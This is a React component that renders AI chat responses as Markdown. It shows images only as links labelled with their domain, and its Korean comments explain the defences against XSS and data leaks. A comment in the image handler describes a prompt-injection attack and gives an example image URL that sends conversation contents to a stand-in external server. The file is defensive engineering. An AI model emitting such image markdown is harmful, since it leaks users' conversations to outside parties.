import ReactMarkdown, { type Components } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import { cn } from 'cn'

interface MarkdownProps {
  // 마크다운 원문 (AI 응답 등)
  children: string
  className?: string
}

const linkProps = { target: '_blank', rel: 'noopener noreferrer' } as const

// 주소에서 도메인만 꺼냄 (예: https://example.com/a.png → example.com)
// //example.com/a.png 처럼 https:가 빠진 주소도 외부 도메인이므로 도메인을 꺼냄
// 도메인이 없는 주소(/local.png 같은 상대 경로 등)는 주소를 그대로 보여 줌
const getHost = (url: string) => {
  try {
    return new URL(url.startsWith('//') ? `https:${url}` : url).host || url
  } catch {
    return url
  }
}

const components: Components = {
  // 링크는 새 탭으로 열어 공부하던 화면을 벗어나지 않게 함
  // (noopener: 열린 페이지가 이 화면을 조작하지 못하게 막음)
  a: ({ href, children }) => (
    <a href={href} {...linkProps}>
      {children}
    </a>
  ),
  // 이미지는 불러오지 않고 링크로만 보여 줌 (눌러야 열림)
  // 이미지는 화면에 그리는 순간 브라우저가 그 주소로 요청을 보냄
  // AI가 프롬프트 인젝션으로 ![](https://외부서버/?data=대화내용) 같은 이미지를 쓰게 되면, 보기만 해도 대화 내용이 외부로 새어 나감
  // 설명 글자만 보이면 어디로 가는지 모르므로 도메인을 함께 보여 줌 (예: 이미지: 설명 (example.com))
  img: ({ src, alt }) =>
    typeof src === 'string' && src ? (
      <a href={src} {...linkProps}>
        이미지: {alt ? `${alt} (${getHost(src)})` : getHost(src)}
      </a>
    ) : (
      <span>{alt}</span>
    ),
}

// 마크다운을 화면 요소(제목·목록·코드 블록·표 등)로 그려 줌
// HTML을 문자열로 끼워 넣지 않고(dangerouslySetInnerHTML 없음) React 요소로 만들기 때문에,
// 내용에 <script> 같은 HTML이 섞여 있어도 실행되지 않고 글자로만 보임 (XSS 방지)
// remark-gfm: 표·취소선·체크박스 같은 GitHub식 문법 지원
const Markdown = ({ children, className }: MarkdownProps) => (
  <div
    className={cn(
      // prose: 마크다운 기본 스타일, prose-sm: 작은 글씨 기준, max-w-none: 부모 너비에 맞춤
      'prose prose-sm prose-neutral max-w-none text-inherit',
      // 첫·마지막 요소의 바깥 여백을 없애 말풍선 안쪽 여백과 겹치지 않게 함
      '[&>*:first-child]:mt-0 [&>*:last-child]:mb-0',
      // 대화에 맞게 문단·목록·제목 간격과 제목 크기를 줄임
      'prose-p:my-2 prose-ol:my-2 prose-ul:my-2 prose-li:my-0.5',
      'prose-headings:mt-3 prose-headings:mb-2 prose-h1:text-base prose-h2:text-base prose-h3:text-sm',
      // AI가 문단 안에서 줄만 바꾼 경우(빈 줄 없이 Enter)도 줄바꿈으로 보여 줌 (마크다운은 원래 한 줄로 이어 붙임)
      'prose-p:whitespace-pre-line',
      // 인라인 코드: 앞뒤 따옴표(`) 표시를 없애고 배경으로 구분 (코드 블록 안의 code에는 적용하지 않음)
      'prose-code:before:content-none prose-code:after:content-none',
      '[&_:not(pre)>code]:rounded [&_:not(pre)>code]:bg-background [&_:not(pre)>code]:px-1 [&_:not(pre)>code]:py-0.5 [&_:not(pre)>code]:font-normal',
      // 코드 블록·표가 말풍선보다 넓으면 가로로 스크롤
      'prose-pre:my-2 prose-pre:rounded-xl prose-table:block prose-table:overflow-x-auto',
      className,
    )}
  >
    <ReactMarkdown remarkPlugins={[remarkGfm]} components={components}>
      {children}
    </ReactMarkdown>
  </div>
)

export default Markdown
